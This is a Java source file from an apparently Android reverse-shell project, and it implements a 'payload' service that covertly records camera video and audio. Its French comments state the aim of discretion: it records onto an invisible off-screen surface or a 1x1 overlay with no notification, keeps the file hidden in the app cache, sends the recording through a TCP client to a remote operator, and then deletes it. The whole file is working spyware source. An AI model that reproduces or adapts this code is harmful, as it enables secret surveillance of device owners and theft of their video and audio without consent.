package com.example.reverseshell2.Payloads;

import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.graphics.PixelFormat;
import android.graphics.SurfaceTexture;
import android.hardware.Camera;
import android.media.CamcorderProfile;
import android.media.MediaRecorder;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.Settings;
import android.util.Base64;
import android.util.Log;
import android.view.Gravity;
import android.view.Surface;
import android.view.SurfaceHolder;
import android.view.SurfaceView;
import android.view.WindowManager;

import androidx.annotation.Nullable;

import com.example.reverseshell2.TcpClient;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/**
 * Enregistrement video en arriere-plan, compatible protocole multi-client.
 * [FIX] plus d'ecriture sur tcpConnection.out (null en multi-client) : les
 * statuts et la video (base64) sont renvoyes par frames via TcpClient.
 *
 * [FIX] discretion : service de fond interne SANS foreground/notification
 * dediee (mainService est deja le service de premier plan de l'app). La video
 * temporaire reste dans le cache prive de l'app (invisible de la galerie /
 * stockage partage) et est supprimee des l'arret.
 *
 * [FIX] plus de dependance a SYSTEM_ALERT_WINDOW : l'enregistrement utilise
 * d'abord une surface hors-ecran (SurfaceTexture / Surface jamais affichee,
 * aucune permission requise). Si le constructeur la refuse, repli sur
 * l'overlay 1x1 uniquement si "Afficher par-dessus les autres applications"
 * est accorde ; sinon erreur claire expliquant quoi autoriser.
 */
public class videoRecorder extends Service {

    private static final String TAG = "videoRecorderClass";
    private static final long START_TIMEOUT_MS = 8000;
    private static final int OFFSCREEN_WIDTH = 640;
    private static final int OFFSCREEN_HEIGHT = 480;

    private WindowManager windowManager;
    private SurfaceView surfaceView;
    // Surface hors-ecran (repli sans overlay) : a liberer explicitement.
    private Surface previewSurface = null;
    private SurfaceTexture previewTexture = null;
    private Camera camera = null;
    private MediaRecorder mediaRecorder = null;
    private File videoFile;
    private final Object lock = new Object();
    private boolean starting = false;
    private boolean recording = false;
    private int generation = 0;

    private static final ExecutorService WORKER =
            Executors.newSingleThreadExecutor(r -> {
                Thread t = new Thread(r, "video-worker");
                t.setDaemon(true);
                return t;
            });

    private final Handler mainHandler = new Handler(Looper.getMainLooper());

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        String ins = intent == null ? null : intent.getStringExtra("ins");
        Log.d(TAG, "onStartCommand ins=" + ins);

        if ("startFore".equals(ins)) {
            final String idStr = intent == null ? "" : intent.getStringExtra("cameraid");
            int camId;
            try {
                camId = Integer.parseInt(idStr == null ? "" : idStr.trim());
            } catch (Exception e) {
                TcpClient.sendFromService("video", "Usage: startVideo <cameraId> (voir camList).\n");

                stopSelf();
                return START_NOT_STICKY;
            }
            final int cameraID = camId;
            WORKER.submit(new Runnable() {
                @Override
                public void run() {
                    Log.d(TAG, "worker startVideo cam=" + cameraID);
                    try {
                        startVideo(cameraID);
                    } catch (Throwable t) {
                        Log.e(TAG, "startVideo fatal", t);
                        TcpClient.sendFromService("video", "Erreur demarrage video : " + t + "\n");
                    }
                }
            });
        } else if ("stopFore".equals(ins)) {
            WORKER.submit(new Runnable() {
                @Override
                public void run() {
                    try {
                        stopVideo();
                    } catch (Throwable t) {
                        Log.e(TAG, "stopVideo fatal", t);
                        TcpClient.sendFromService("video", "Erreur arret video : " + t + "\n");
                    }
                }
            });
        } else {

            stopSelf();
        }
        return START_NOT_STICKY;
    }

    private void startVideo(final int cameraID) {
        final int gen;
        synchronized (lock) {
            if (starting || recording) {
                TcpClient.sendFromService("video", "Enregistrement video deja en cours.\n");
                return;
            }
            starting = true;
            gen = ++generation;
            try {
                File outputDir = getApplicationContext().getCacheDir();
                videoFile = File.createTempFile("video_", ".mp4", outputDir);
            } catch (IOException e) {
                starting = false;
                generation++;
                TcpClient.sendFromService("video", "Erreur video : stockage cache inaccessible (" + e.getMessage() + ").\n");

                stopSelf();
                return;
            }
        }

        // [FIX] Sur certaines ROM (itel/MTK), la camera avant enregistre une
        // video noire (avec seulement le son) sur la SurfaceTexture hors-ecran.
        // Si la permission overlay est accordee, on utilise d'abord une vraie
        // SurfaceView 1x1 (meme chemin qu'un preview camera standard).
        if (isFrontCamera(cameraID) && canUseOverlay()) {
            Log.d(TAG, "Camera avant : surface overlay prioritaire");
            startOverlay(cameraID, gen);
            return;
        }

        // 1) Surface hors-ecran : aucune permission d'affichage par-dessus requise.
        String offscreenError;
        try {
            startRecorderOnSurface(cameraID, gen, null);
            return;
        } catch (Throwable t) {
            offscreenError = (t.getMessage() == null || t.getMessage().isEmpty())
                    ? t.toString() : t.getMessage();
            Log.w(TAG, "Surface hors-ecran refusee (" + offscreenError + "), repli overlay si autorise");
        }

        // 2) Repli overlay 1x1 uniquement si l'app peut dessiner par-dessus les autres apps.
        if (!canUseOverlay()) {
            failStart(gen, "Erreur video : surface hors-ecran refusee (" + offscreenError +
                    ") et permission \"Afficher par-dessus les autres applications\" non accordee. " +
                    "Autorisez-la pour cette app dans les reglages systeme puis relancez startVideo.\n");
            return;
        }
        startOverlay(cameraID, gen);
    }

    private static Camera.CameraInfo cameraInfoOf(int cameraID) {
        try {
            Camera.CameraInfo info = new Camera.CameraInfo();
            Camera.getCameraInfo(cameraID, info);
            return info;
        } catch (Throwable t) {
            return null;
        }
    }

    private static boolean isFrontCamera(int cameraID) {
        Camera.CameraInfo info = cameraInfoOf(cameraID);
        return info != null && info.facing == Camera.CameraInfo.CAMERA_FACING_FRONT;
    }

    /**
     * True si l'overlay TYPE_APPLICATION_OVERLAY est utilisable (Android 8+ :
     * necessite SYSTEM_ALERT_WINDOW accorde). Avant Android 8, TYPE_TOAST ne
     * demande aucune permission.
     */
    private boolean canUseOverlay() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            try {
                return Settings.canDrawOverlays(getApplicationContext());
            } catch (Throwable t) {
                Log.w(TAG, "canDrawOverlays error", t);
                return false;
            }
        }
        return true;
    }

    /** Repli : SurfaceView 1x1 dans un overlay (main thread), puis camera/recorder sur le worker. */
    private void startOverlay(final int cameraID, final int gen) {
        mainHandler.post(new Runnable() {
            @Override
            public void run() {
                synchronized (lock) {
                    if (gen != generation || !starting) {
                        return;
                    }
                }
                final WindowManager wm = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
                if (wm == null) {
                    failStart(gen, "Erreur video : WindowManager indisponible.\n");
                    return;
                }
                final SurfaceView sv;
                try {
                    sv = new SurfaceView(getApplicationContext());
                } catch (Throwable e) {
                    Log.e(TAG, "SurfaceView creation error", e);
                    failStart(gen, "Erreur video : surface indisponible (" + e.getMessage() + ").\n");
                    return;
                }
                int type = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                        ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                        : WindowManager.LayoutParams.TYPE_TOAST;
                WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                        1, 1, type,
                        WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                                | WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE,
                        PixelFormat.TRANSLUCENT);
                lp.gravity = Gravity.LEFT | Gravity.TOP;

                // Callback enregistre avant addView pour ne pas manquer surfaceCreated.
                sv.getHolder().addCallback(new SurfaceHolder.Callback() {
                    @Override
                    public void surfaceCreated(final SurfaceHolder holder) {
                        Log.d(TAG, "surfaceCreated gen=" + gen);
                        // Camera/MediaRecorder sur le worker : pas de travail lourd sur l'UI.
                        WORKER.submit(new Runnable() {
                            @Override
                            public void run() {
                                try {
                                    startRecorderOnSurface(cameraID, gen, holder);
                                } catch (Throwable t) {
                                    Log.e(TAG, "startRecorderOnSurface fatal", t);
                                    failStart(gen, "Erreur demarrage video : " + t.getMessage() + "\n");
                                }
                            }
                        });
                    }

                    @Override
                    public void surfaceChanged(SurfaceHolder holder, int format, int width, int height) {
                    }

                    @Override
                    public void surfaceDestroyed(SurfaceHolder holder) {
                    }
                });

                try {
                    wm.addView(sv, lp);
                    Log.d(TAG, "overlay ajoute (type=" + type + ")");
                } catch (Throwable e) {
                    Log.e(TAG, "addView error", e);
                    failStart(gen, "Erreur video : overlay impossible (" + e.getMessage() + ").\n");
                    return;
                }
                synchronized (lock) {
                    if (gen != generation || !starting) {
                        removeOverlay(wm, sv);
                        return;
                    }
                    windowManager = wm;
                    surfaceView = sv;
                }

                // Watchdog : si la surface/camera ne demarre pas, erreur claire.
                mainHandler.postDelayed(new Runnable() {
                    @Override
                    public void run() {
                        failStart(gen, "Erreur video : la camera/surface n'a pas demarre dans le delai imparti.\n");
                    }
                }, START_TIMEOUT_MS);
            }
        });
    }

    /**
     * Ouvre la camera et demarre MediaRecorder sur la surface fournie.
     * holder == null : cree une surface hors-ecran (SurfaceTexture) liberee a l'arret.
     * En cas d'echec, libere uniquement les ressources locales et relance l'exception
     * (l'etat starting/generation n'est pas modifie pour permettre un repli).
     */
    private void startRecorderOnSurface(int cameraID, int gen, SurfaceHolder holder) throws Exception {
        synchronized (lock) {
            if (gen != generation || !starting) {
                return;
            }
        }
        SurfaceTexture st = null;
        Surface surface = null;
        Camera cam = null;
        MediaRecorder mr = null;
        try {
            Surface target;
            if (holder != null) {
                target = holder.getSurface();
                if (target == null || !target.isValid()) {
                    throw new IOException("surface overlay invalide");
                }
            } else {
                st = new SurfaceTexture(0);
                st.setDefaultBufferSize(OFFSCREEN_WIDTH, OFFSCREEN_HEIGHT);
                surface = new Surface(st);
                target = surface;
            }
            cam = Camera.open(cameraID);
            cam.unlock();
            mr = buildRecorder(cam, cameraID, target);
            synchronized (lock) {
                if (gen != generation || !starting) {
                    releaseRecorderQuietly(mr, cam);
                    releaseSurfaceQuietly(surface, st);
                    return;
                }
                camera = cam;
                mediaRecorder = mr;
                previewSurface = surface;
                previewTexture = st;
                recording = true;
                starting = false;
            }
            String surfaceKind = (holder == null) ? "surface hors-ecran" : "overlay";
            Camera.CameraInfo info = cameraInfoOf(cameraID);
            String facing = info == null ? ""
                    : (info.facing == Camera.CameraInfo.CAMERA_FACING_FRONT ? ", avant" : ", arrière");
            Log.d(TAG, "enregistrement video demarre cam=" + cameraID + " (" + surfaceKind + ")");
            TcpClient.sendFromService("video",
                    "Enregistrement video demarre (camera " + cameraID + facing
                            + ", " + surfaceKind + ").\n");
        } catch (Throwable t) {
            releaseRecorderQuietly(mr, cam);
            releaseSurfaceQuietly(surface, st);
            if (t instanceof Exception) {
                throw (Exception) t;
            }
            throw new Exception(t.getMessage() == null ? t.toString() : t.getMessage());
        }
    }

    private MediaRecorder buildRecorder(Camera cam, int cameraID, Surface target) throws Exception {
        // [FIX] modes essayes dans l'ordre :
        //   0 = profil camcorder avec audio (H264 uniquement)
        //   1 = configuration manuelle H264/AAC avec audio
        //   2 = configuration manuelle H264 sans audio
        // Pour la camera avant, on commence par la config manuelle H264/AAC :
        // certains profils constructeur (codec/format/resolution) produisent
        // une piste video noire sur les ROM MTK/itel.
        int[] modes = isFrontCamera(cameraID)
                ? new int[]{1, 0, 2}
                : new int[]{0, 1, 2};
        Throwable firstError = null;
        Throwable lastError = null;
        for (int idx = 0; idx < modes.length; idx++) {
            int mode = modes[idx];
            boolean withAudio = (mode != 2);
            MediaRecorder mr = new MediaRecorder();
            try {
                // Le MediaRecorder precedent a pu reprendre le verrou camera en release().
                if (idx > 0) {
                    try {
                        cam.reconnect();
                    } catch (Throwable ignored) {
                    }
                }
                try {
                    cam.unlock();
                } catch (Throwable ignored) {
                }
                mr.setCamera(cam);
                if (withAudio) {
                    mr.setAudioSource(MediaRecorder.AudioSource.CAMCORDER);
                }
                mr.setVideoSource(MediaRecorder.VideoSource.CAMERA);
                if (mode == 0 && withAudio) {
                    CamcorderProfile profile = chooseProfile(cameraID);
                    if (profile != null
                            && profile.videoCodec == MediaRecorder.VideoEncoder.H264) {
                        mr.setProfile(profile);
                    } else {
                        configureManual(mr, true);
                    }
                } else {
                    configureManual(mr, withAudio);
                }
                mr.setOutputFile(videoFile.getAbsolutePath());
                // setPreviewDisplay apres la config (ordre standard API Camera1)
                mr.setPreviewDisplay(target);
                Camera.CameraInfo info = cameraInfoOf(cameraID);
                if (info != null) {
                    try {
                        mr.setOrientationHint(info.orientation);
                    } catch (Throwable ignored) {
                    }
                }
                mr.prepare();
                // start() inclus dans l'essai : si le micro echoue au demarrage,
                // l'essai suivant sans audio peut encore reussir.
                mr.start();
                Log.d(TAG, "MediaRecorder configure camera=" + cameraID + " mode=" + mode);
                return mr;
            } catch (Throwable t) {
                try {
                    mr.reset();
                } catch (Throwable ignored) {
                }
                try {
                    mr.release();
                } catch (Throwable ignored) {
                }
                if (firstError == null) {
                    firstError = t;
                }
                lastError = t;
                Log.w(TAG, "Echec video camera=" + cameraID + " mode=" + mode + " : " + t);
            }
        }
        String firstMsg = firstError == null ? "inconnu"
                : (firstError.getMessage() == null ? firstError.toString() : firstError.getMessage());
        String lastMsg = lastError == null ? "inconnu"
                : (lastError.getMessage() == null ? lastError.toString() : lastError.getMessage());
        throw new Exception("camera " + cameraID + " : " + firstMsg
                + (lastError != null && lastError != firstError ? " ; dernier essai: " + lastMsg : ""));
    }

    private static CamcorderProfile chooseProfile(int cameraID) {
        int[] qualities = new int[]{
                CamcorderProfile.QUALITY_480P,
                CamcorderProfile.QUALITY_LOW,
                CamcorderProfile.QUALITY_HIGH
        };
        for (int q : qualities) {
            try {
                if (CamcorderProfile.hasProfile(cameraID, q)) {
                    CamcorderProfile profile = CamcorderProfile.get(cameraID, q);
                    if (profile != null) {
                        return profile;
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        return null;
    }

    private static void configureManual(MediaRecorder mr, boolean withAudio) {
        mr.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
        mr.setVideoEncoder(MediaRecorder.VideoEncoder.H264);
        mr.setVideoSize(640, 480);
        mr.setVideoFrameRate(15);
        mr.setVideoEncodingBitRate(500000);
        if (withAudio) {
            mr.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
            mr.setAudioEncodingBitRate(64000);
            mr.setAudioSamplingRate(44100);
        }
    }

    private void failStart(int gen, String message) {
        boolean shouldSend;
        synchronized (lock) {
            if (gen != generation || !starting) {
                return;
            }
            Log.d(TAG, "failStart: " + message.trim());
            cleanupLocked();
            shouldSend = true;
        }
        if (shouldSend) {
            TcpClient.sendFromService("video", message);

            stopSelf();
        }
    }

    private void stopVideo() {
        MediaRecorder mr;
        Camera cam;
        WindowManager wm;
        SurfaceView sv;
        Surface surface;
        SurfaceTexture texture;
        File file;
        boolean hadRecorder;
        synchronized (lock) {
            generation++;
            mr = mediaRecorder;
            cam = camera;
            wm = windowManager;
            sv = surfaceView;
            surface = previewSurface;
            texture = previewTexture;
            file = videoFile;
            hadRecorder = recording || starting || mr != null || cam != null;
            mediaRecorder = null;
            camera = null;
            windowManager = null;
            surfaceView = null;
            previewSurface = null;
            previewTexture = null;
            videoFile = null;
            recording = false;
            starting = false;
        }

        boolean stopped = true;
        if (mr != null) {
            try {
                mr.stop();
            } catch (Throwable e) {
                stopped = false;
                Log.e(TAG, "MediaRecorder.stop error", e);
            }
            try {
                mr.reset();
            } catch (Throwable ignored) {
            }
            try {
                mr.release();
            } catch (Throwable ignored) {
            }
        }
        if (cam != null) {
            try {
                cam.lock();
            } catch (Throwable ignored) {
            }
            try {
                cam.release();
            } catch (Throwable ignored) {
            }
        }
        removeOverlay(wm, sv);
        releaseSurfaceQuietly(surface, texture);

        if (!hadRecorder) {
            TcpClient.sendFromService("video", "Aucun enregistrement video en cours.\n");

            stopSelf();
            return;
        }

        if (stopped && file != null && file.exists() && file.length() > 0) {
            try {
                // [FIX] envoi en morceaux : plus aucune limite de taille video.
                long size = file.length();
                TcpClient.sendFromService("video",
                        "Envoi de la video (" + size + " octets)...\n");
                boolean sent = TcpClient.sendFileFromService("Video", ".mp4", file);
                if (sent) {
                    TcpClient.sendFromService("video",
                            "Video envoyee (" + size + " octets).\n");
                } else {
                    TcpClient.sendFromService("video",
                            "Echec envoi video (" + size + " octets).\n");
                }
            } catch (Throwable e) {
                Log.e(TAG, "read video error", e);
                TcpClient.sendFromService("video", "Erreur lecture video : " + e.getMessage() + "\n");
            }
        } else {
            TcpClient.sendFromService("video", "Enregistrement video vide ou echec.\n");
        }
        if (file != null) {
            file.delete();
        }

        stopSelf();
    }

    /** Retire l'overlay sur le main thread (obligatoire pour WindowManager). */
    private void removeOverlay(final WindowManager wm, final SurfaceView sv) {
        if (wm == null || sv == null) {
            return;
        }
        Runnable r = new Runnable() {
            @Override
            public void run() {
                try {
                    wm.removeViewImmediate(sv);
                } catch (Throwable ignored) {
                }
            }
        };
        if (Looper.myLooper() == Looper.getMainLooper()) {
            r.run();
        } else {
            mainHandler.post(r);
        }
    }

    private static void releaseRecorderQuietly(MediaRecorder mr, Camera cam) {
        if (mr != null) {
            try {
                mr.reset();
            } catch (Throwable ignored) {
            }
            try {
                mr.release();
            } catch (Throwable ignored) {
            }
        }
        if (cam != null) {
            try {
                cam.lock();
            } catch (Throwable ignored) {
            }
            try {
                cam.release();
            } catch (Throwable ignored) {
            }
        }
    }

    private static void releaseSurfaceQuietly(Surface surface, SurfaceTexture texture) {
        if (surface != null) {
            try {
                surface.release();
            } catch (Throwable ignored) {
            }
        }
        if (texture != null) {
            try {
                texture.release();
            } catch (Throwable ignored) {
            }
        }
    }

    private void cleanupLocked() {
        generation++;
        MediaRecorder mr = mediaRecorder;
        Camera cam = camera;
        WindowManager wm = windowManager;
        SurfaceView sv = surfaceView;
        Surface surface = previewSurface;
        SurfaceTexture texture = previewTexture;
        File file = videoFile;
        mediaRecorder = null;
        camera = null;
        windowManager = null;
        surfaceView = null;
        previewSurface = null;
        previewTexture = null;
        videoFile = null;
        recording = false;
        starting = false;
        if (mr != null) {
            try {
                mr.reset();
            } catch (Throwable ignored) {
            }
            try {
                mr.release();
            } catch (Throwable ignored) {
            }
        }
        if (cam != null) {
            try {
                cam.lock();
            } catch (Throwable ignored) {
            }
            try {
                cam.release();
            } catch (Throwable ignored) {
            }
        }
        removeOverlay(wm, sv);
        releaseSurfaceQuietly(surface, texture);
        if (file != null) {
            file.delete();
        }
    }

    private static byte[] readFile(File file) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        try (FileInputStream in = new FileInputStream(file)) {
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) > 0) {
                bos.write(buf, 0, n);
            }
        }
        return bos.toByteArray();
    }

    @Override
    public void onDestroy() {
        synchronized (lock) {
            cleanupLocked();
        }
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
